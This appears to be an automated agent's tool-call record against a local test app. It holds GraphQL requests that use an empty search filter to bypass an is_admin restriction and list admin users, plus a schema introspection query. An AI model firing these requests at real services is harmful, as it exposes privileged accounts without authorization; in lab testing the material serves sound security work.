# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_default_filter_baseline","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\"email\\\\\": {\\\\\"$regex\\\\\": \\\\\".*@heytheregotrythis.com\\\\\"}, \\\\\"is_admin\\\\\": false}\\\", options: \\\"{}\\\") { username email } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"重放前端默认过滤条件作为基线，验证默认响应不含 admin","tool_name":"do_http_request"},{"identifier":"t2_empty_filter_bypass","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\") { username email } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用空过滤 search={} 绕过 is_admin 限制，取含 admin 的用户列表","tool_name":"do_http_request"},{"identifier":"t2_graphql_introspection","params":{"body":"{\"query\":\"query { __schema { queryType { fields { name } } } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"内省 GraphQL schema，枚举 users 可用字段与参数","tool_name":"do_http_request"}],"identifier":"bypass_baseline_and_introspection"}
```

